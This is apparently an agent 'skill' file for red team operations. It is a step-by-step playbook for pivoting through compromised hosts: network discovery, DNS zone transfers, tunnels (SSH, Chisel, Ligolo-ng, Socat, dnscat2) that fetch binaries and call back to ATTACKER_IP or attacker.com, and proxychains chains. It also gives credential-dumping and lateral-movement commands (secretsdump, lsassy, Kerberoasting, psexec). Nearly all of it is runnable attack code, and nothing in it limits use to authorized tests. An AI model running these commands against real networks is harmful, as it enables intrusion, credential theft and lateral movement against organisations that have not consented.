---
name: multi-pivot
description: >
  Multi-network pivoting skill for red team operations. Covers network discovery,
  tunnel setup (SSH, Chisel, Ligolo-ng, Socat), multi-hop chains, proxychains
  configuration, scanning through pivots, and high-value target identification.
metadata:
  type: skill
  tags:
    - pivoting
    - lateral-movement
    - tunneling
    - networking
    - red-team
  mitre_attack:
    - T1572 - Protocol Tunneling
    - T1090 - Proxy
    - T1021 - Remote Services
    - T1049 - System Network Connections Discovery
    - T1016 - System Network Configuration Discovery
    - T1018 - Remote System Discovery
---

# Multi-Network Pivoting

## Overview

After gaining initial access to a host, the worker must map the network topology,
identify additional reachable networks, and establish tunnels to pivot through
compromised hosts into new network segments. This skill covers the complete pivoting
workflow from single-hop to multi-hop chains.

## 1. Network Discovery

### Current Host Assessment

```bash
echo "=== Network Interfaces ==="
ip addr show 2>/dev/null || ifconfig -a 2>/dev/null

echo "=== Routing Table ==="
ip route show 2>/dev/null || route -n 2>/dev/null || netstat -rn 2>/dev/null

echo "=== ARP Table (nearby hosts) ==="
ip neigh show 2>/dev/null || arp -a 2>/dev/null

echo "=== DNS Configuration ==="
cat /etc/resolv.conf
cat /etc/hosts

echo "=== Active Connections ==="
ss -tlnp 2>/dev/null || netstat -tlnp 2>/dev/null
ss -tnp 2>/dev/null || netstat -tnp 2>/dev/null

echo "=== Listening Services ==="
ss -tlnp 2>/dev/null | awk 'NR>1 {print $4, $6}'
```

### Identifying Additional Networks

```bash
# Multiple interfaces = multiple networks
ip addr show | grep "inet " | grep -v "127.0.0.1" | awk '{print $2}'

# Routes to other subnets
ip route | grep -v default | grep -v "linkdown"

# DNS zone transfers (discover internal domains)
DOMAIN=$(cat /etc/resolv.conf | grep search | awk '{print $2}')
DNS_SERVER=$(cat /etc/resolv.conf | grep nameserver | head -1 | awk '{print $2}')
dig axfr $DOMAIN @$DNS_SERVER 2>/dev/null
dig axfr _msdcs.$DOMAIN @$DNS_SERVER 2>/dev/null

# Discover internal DNS names
for sub in dc ad exchange mail sql db web app file vpn; do
  result=$(dig +short $sub.$DOMAIN @$DNS_SERVER 2>/dev/null)
  [ -n "$result" ] && echo "$sub.$DOMAIN -> $result"
done

# Discover subnets from ARP/connections
ss -tnp 2>/dev/null | awk '{print $5}' | grep -oP '\d+\.\d+\.\d+' | sort -u | while read subnet; do
  echo "Reachable subnet: ${subnet}.0/24"
done
```

### Quick Subnet Scan

```bash
# Ping sweep (fastest, works without tools)
subnet_scan() {
  SUBNET=$1
  echo "Scanning $SUBNET..."
  for i in $(seq 1 254); do
    (ping -c 1 -W 1 ${SUBNET}.${i} &>/dev/null && echo "ALIVE: ${SUBNET}.${i}") &
    [ $((i % 50)) -eq 0 ] && wait
  done
  wait
}

# Scan known subnets
for subnet in $(ip route | grep -v default | awk '{print $1}' | grep -oP '\d+\.\d+\.\d+'); do
  subnet_scan $subnet
done

# TCP scan without nmap (using bash)
port_scan() {
  HOST=$1
  for port in 22 80 443 445 3389 5985 8080 8443 3306 5432 1433 6379 27017 88 389 636 53 25 110 143; do
    (echo >/dev/tcp/$HOST/$port) 2>/dev/null && echo "$HOST:$port OPEN"
  done
}

# If nmap available
nmap -sn ${SUBNET}.0/24 -oG - 2>/dev/null | grep "Up" | awk '{print $2}'
nmap -sT -Pn -F --open $TARGET 2>/dev/null
```

## 2. Tunnel Setup

### 2.1 SSH Tunneling

The most common and reliable method when SSH access is available.

```bash
# SOCKS Proxy (access entire remote network)
ssh -D 1080 -N -f user@pivot_host
# Now configure tools to use SOCKS5 proxy at 127.0.0.1:1080

# Local Port Forward (access specific host:port through pivot)
ssh -L 8080:target_internal:80 -N -f user@pivot_host
# Access target_internal:80 via localhost:8080

# Remote Port Forward (let pivot reach back to us)
ssh -R 9999:localhost:4444 -N -f user@pivot_host
# pivot_host:9999 → our localhost:4444

# Dynamic SOCKS + multiple port forwards
ssh -D 1080 \
    -L 445:dc01.internal:445 \
    -L 5985:dc01.internal:5985 \
    -L 3389:target.internal:3389 \
    -N -f user@pivot_host

# SSH through jump host (ProxyJump)
ssh -J user@pivot1 user@pivot2
ssh -J user@pivot1,user@pivot2 user@final_target

# SSH config for persistent multi-hop
cat >> ~/.ssh/config << 'SSHCONF'
Host pivot1
  HostName 10.10.10.1
  User compromised_user
  IdentityFile /path/to/key
  DynamicForward 1080

Host pivot2
  HostName 172.16.0.5
  User admin
  ProxyJump pivot1
  DynamicForward 1081

Host final_target
  HostName 192.168.1.100
  User admin
  ProxyJump pivot2
SSHCONF
```

### 2.2 Chisel Tunneling

Best option when SSH is not available. Single binary, no installation needed.

```bash
# === ATTACKER MACHINE ===
# Start Chisel server (reverse mode)
chisel server -p 8080 --reverse

# === PIVOT HOST ===
# Download chisel (single binary)
curl -L https://github.com/jpillora/chisel/releases/latest/download/chisel_linux_amd64.gz -o /tmp/chisel.gz
gunzip /tmp/chisel.gz && chmod +x /tmp/chisel

# SOCKS proxy (reverse)
/tmp/chisel client ATTACKER_IP:8080 R:socks

# Port forward (reverse)
/tmp/chisel client ATTACKER_IP:8080 R:445:DC01_IP:445 R:5985:DC01_IP:5985

# Forward SOCKS (pivot host → attacker acts as SOCKS server)
# On attacker: chisel server -p 8080
# On pivot: chisel client ATTACKER_IP:8080 1080:socks
```

### 2.3 Ligolo-ng Tunneling

Best for multi-hop and creating virtual network interfaces.

```bash
# === ATTACKER MACHINE ===
# Start proxy
sudo ip tuntap add user $(whoami) mode tun ligolo
sudo ip link set ligolo up
./proxy -selfcert -laddr 0.0.0.0:11601

# === PIVOT HOST ===
# Download agent
curl -L -o /tmp/agent https://github.com/nicocha30/ligolo-ng/releases/latest/download/agent_linux_amd64
chmod +x /tmp/agent
/tmp/agent -connect ATTACKER_IP:11601 -ignore-cert

# === ATTACKER MACHINE (in ligolo console) ===
# Select session
session
# Start tunnel
start
# Add route to internal network
sudo ip route add 172.16.0.0/24 dev ligolo

# Now tools work directly against 172.16.0.0/24 from attacker
nmap -sT 172.16.0.0/24
crackmapexec smb 172.16.0.0/24

# For double pivot (through second network):
# 1. Add listener on first agent
listener_add --addr 0.0.0.0:11601 --to 127.0.0.1:11601 --tcp
# 2. Connect second agent through first pivot
/tmp/agent -connect PIVOT1_IP:11601 -ignore-cert
# 3. Add route for second network
sudo ip route add 192.168.1.0/24 dev ligolo
```

### 2.4 Socat Relaying

Lightweight option for simple port forwards.

```bash
# Simple port forward
socat TCP-LISTEN:8080,fork TCP:target_internal:80 &

# SOCKS proxy (requires socat with OpenSSL)
socat TCP-LISTEN:1080,fork SOCKS4a:pivot_host:target:port

# Relay chain
# Pivot 1: forward to pivot 2
socat TCP-LISTEN:9999,fork TCP:PIVOT2_IP:9999 &
# Pivot 2: forward to final target
socat TCP-LISTEN:9999,fork TCP:FINAL_TARGET:445 &

# UDP relay (for DNS tunneling, etc.)
socat UDP-LISTEN:5353,fork UDP:DNS_SERVER:53 &

# Encrypted relay with SSL
socat OPENSSL-LISTEN:443,cert=server.pem,verify=0,fork TCP:target:80 &
```

### 2.5 Other Methods

```bash
# plink (Windows PuTTY command line)
plink.exe -ssh -D 1080 -N user@pivot_host
plink.exe -ssh -L 445:dc01:445 -N user@pivot_host

# netsh (Windows built-in)
netsh interface portproxy add v4tov4 listenport=8080 listenaddress=0.0.0.0 connectport=80 connectaddress=target_internal

# Meterpreter autoroute
# In meterpreter session:
run autoroute -s 172.16.0.0/24
run auxiliary/server/socks_proxy SRVHOST=127.0.0.1 SRVPORT=1080

# rpivot (reverse SOCKS proxy)
# Server (attacker): python server.py --server-port 9999 --server-ip 0.0.0.0
# Client (pivot): python client.py --server-ip ATTACKER_IP --server-port 9999

# dnscat2 (DNS-based tunnel, bypasses firewalls)
# Server: ruby dnscat2.rb attacker.com
# Client: ./dnscat --dns domain=attacker.com
```

## 3. ProxyChains Configuration

### Single Hop

```bash
# /etc/proxychains4.conf or ~/.proxychains/proxychains.conf
cat > /tmp/proxychains.conf << 'PROXY'
strict_chain
proxy_dns
tcp_read_time_out 15000
tcp_connect_time_out 8000

[ProxyList]
socks5 127.0.0.1 1080
PROXY

# Use it
proxychains4 -f /tmp/proxychains.conf nmap -sT -Pn target_internal
proxychains4 -f /tmp/proxychains.conf curl http://target_internal
```

### Multi-Hop Chain

```bash
# Chain through multiple SOCKS proxies
cat > /tmp/proxychains_multi.conf << 'PROXY'
strict_chain
proxy_dns
tcp_read_time_out 15000
tcp_connect_time_out 8000

[ProxyList]
# Hop 1: SSH SOCKS on pivot1
socks5 127.0.0.1 1080
# Hop 2: Chisel SOCKS on pivot2 (forwarded through hop 1)
socks5 127.0.0.1 1081
# Hop 3: If needed
socks5 127.0.0.1 1082
PROXY

# dynamic_chain allows skipping dead proxies
cat > /tmp/proxychains_dynamic.conf << 'PROXY'
dynamic_chain
proxy_dns
tcp_read_time_out 15000
tcp_connect_time_out 8000

[ProxyList]
socks5 127.0.0.1 1080
socks5 127.0.0.1 1081
PROXY
```

## 4. Scanning Through Pivots

### Important Limitations

```
TCP Connect scans only (-sT) through SOCKS proxies.
SYN scans (-sS), UDP scans, ICMP do NOT work through SOCKS.
Use Ligolo-ng for full scan capabilities (creates a tun interface).
```

### Nmap Through Proxy

```bash
# TCP connect scan only (no SYN scan through SOCKS)
proxychains4 nmap -sT -Pn -n --open -T4 \
  -p 21,22,23,25,53,80,88,110,135,139,143,389,443,445,636,993,995,1433,1521,3306,3389,5432,5900,5985,5986,8080,8443,9200,27017 \
  TARGET_IP 2>/dev/null

# Scan subnet (slower but works)
proxychains4 nmap -sT -Pn -n --open -T3 -p 22,80,445,3389 TARGET_SUBNET/24 2>/dev/null
```

### CrackMapExec / NetExec Through Proxy

```bash
# SMB enumeration
proxychains4 crackmapexec smb TARGET_SUBNET/24
proxychains4 crackmapexec smb TARGET -u user -p pass --shares
proxychains4 crackmapexec smb TARGET -u user -p pass --sam
proxychains4 crackmapexec smb TARGET -u user -p pass -M lsassy

# WinRM
proxychains4 crackmapexec winrm TARGET -u user -p pass -x "whoami"

# MSSQL
proxychains4 crackmapexec mssql TARGET -u sa -p password -q "SELECT name FROM sys.databases"
```

### Impacket Through Proxy

```bash
# SMB client
proxychains4 smbclient.py domain/user:pass@TARGET

# WMI exec
proxychains4 wmiexec.py domain/user:pass@TARGET

# PSExec
proxychains4 psexec.py domain/user:pass@TARGET

# Secretsdump
proxychains4 secretsdump.py domain/user:pass@TARGET

# Kerberoasting through proxy
proxychains4 GetUserSPNs.py -dc-ip DC_IP domain/user:pass -request
```

### Evil-WinRM Through Proxy

```bash
proxychains4 evil-winrm -i TARGET -u user -p pass
```

### Metasploit with Proxy

```bash
# In msfconsole
setg Proxies socks5:127.0.0.1:1080
setg ReverseAllowProxy true
# Or per module
set Proxies socks5:127.0.0.1:1080
```

## 5. High-Value Target Identification

### By Port/Service

```
Port    Service              Why High-Value
----    -------              ---------------
88      Kerberos             → Domain Controller
389     LDAP                 → Domain Controller
636     LDAPS                → Domain Controller
445     SMB                  → File shares, lateral movement
5985    WinRM                → Remote management (PS Remoting)
5986    WinRM (HTTPS)        → Remote management (PS Remoting)
3389    RDP                  → Remote desktop
1433    MSSQL                → Database (often has linked servers)
3306    MySQL                → Database
5432    PostgreSQL           → Database
1521    Oracle               → Database
6379    Redis                → Cache/DB (often unauth)
9200    Elasticsearch        → Data store (often unauth)
27017   MongoDB              → Database (often unauth)
8080    Web/Management       → Application servers
8443    Web (HTTPS)          → Management consoles
10250   Kubelet              → Kubernetes node
2379    etcd                 → Kubernetes secrets
22      SSH                  → Jump host, lateral
161     SNMP                 → Network device management
```

### By Role

```bash
# Domain Controllers
nmap -sT -Pn -p 88,389,636 SUBNET/24 --open 2>/dev/null | grep "open"

# Database servers
nmap -sT -Pn -p 1433,3306,5432,1521,6379,27017 SUBNET/24 --open 2>/dev/null | grep "open"

# Windows management
nmap -sT -Pn -p 5985,3389,445 SUBNET/24 --open 2>/dev/null | grep "open"

# Network equipment (SNMP, SSH, Telnet, HTTP management)
nmap -sT -Pn -p 22,23,80,161,443,8080 SUBNET/24 --open 2>/dev/null | grep "open"
```

## 6. Multi-Hop Architecture Examples

### Example 1: Corporate Network (3 hops)

```
Attacker → DMZ (pivot1) → Corporate LAN (pivot2) → Restricted VLAN (target)

Setup:
1. SSH SOCKS on pivot1:    ssh -D 1080 -N user@pivot1
2. Chisel on pivot2:       proxychains4 chisel client PIVOT1:8080 R:1081:socks
   (run chisel server on pivot1 first)
3. ProxyChains config:
   socks5 127.0.0.1 1080   # To corporate LAN
   socks5 127.0.0.1 1081   # To restricted VLAN
```

### Example 2: AWS VPC Peering (2 hops)

```
Attacker → Bastion (10.0.1.0/24) → App VPC (10.0.2.0/24) → Data VPC (10.0.3.0/24)

Setup:
1. SSM or SSH to bastion
2. Ligolo-ng agent on bastion → route 10.0.2.0/24
3. Ligolo-ng agent on app server (via tunnel) → route 10.0.3.0/24
```

### Example 3: Active Directory Multi-Forest

```
Attacker → Domain A (pivot1) → Trust → Domain B (pivot2) → Forest Trust → Domain C

Setup:
1. Initial access to Domain A host
2. Pivot to Domain B DC via trust relationship
3. Use cross-forest trust for Domain C access
4. Each hop needs its own SOCKS port for tool routing
```

## 7. Pivot Decision Tree

```
Have access to a host?
├── Multiple network interfaces?
│   ├── YES → Each interface = new network to explore
│   │   ├── Set up tunnel to each network
│   │   └── Scan and enumerate each
│   └── NO → Check routing table for reachable subnets
├── Can SSH outbound?
│   └── YES → Use SSH tunneling (most reliable)
├── Can reach attacker on any port?
│   ├── YES → Chisel reverse SOCKS (single binary)
│   └── NO → Check DNS/ICMP/HTTP outbound
├── Only HTTP outbound?
│   └── Chisel over HTTP, or HTTP tunnel
├── Only DNS outbound?
│   └── dnscat2 or iodine DNS tunnel
├── Need full routing (not just SOCKS)?
│   └── Ligolo-ng (creates tun interface)
└── Windows host, no tools?
    ├── netsh portproxy (built-in)
    ├── plink.exe (PuTTY CLI)
    └── PowerShell port forwarding
```

## 8. Tunnel Management

### Keeping Tunnels Alive

```bash
# SSH with keepalive
ssh -o ServerAliveInterval=60 -o ServerAliveCountMax=3 -D 1080 -N -f user@pivot

# Autossh for automatic reconnection
autossh -M 0 -o "ServerAliveInterval 30" -o "ServerAliveCountMax 3" -D 1080 -N user@pivot

# Check tunnel status
ss -tlnp | grep -E "1080|1081|1082"
ps aux | grep -E "ssh.*-D|chisel|ligolo"

# Kill specific tunnel
kill $(ps aux | grep "ssh.*-D 1080" | grep -v grep | awk '{print $2}')
```

### Verifying Pivot Connectivity

```bash
# Test SOCKS proxy
curl -x socks5h://127.0.0.1:1080 http://TARGET_INTERNAL 2>/dev/null

# Test specific port forward
curl http://127.0.0.1:LOCAL_PORT 2>/dev/null

# Test with proxychains
proxychains4 curl http://TARGET_INTERNAL 2>/dev/null
proxychains4 nc -zv TARGET_INTERNAL 445 2>&1
```
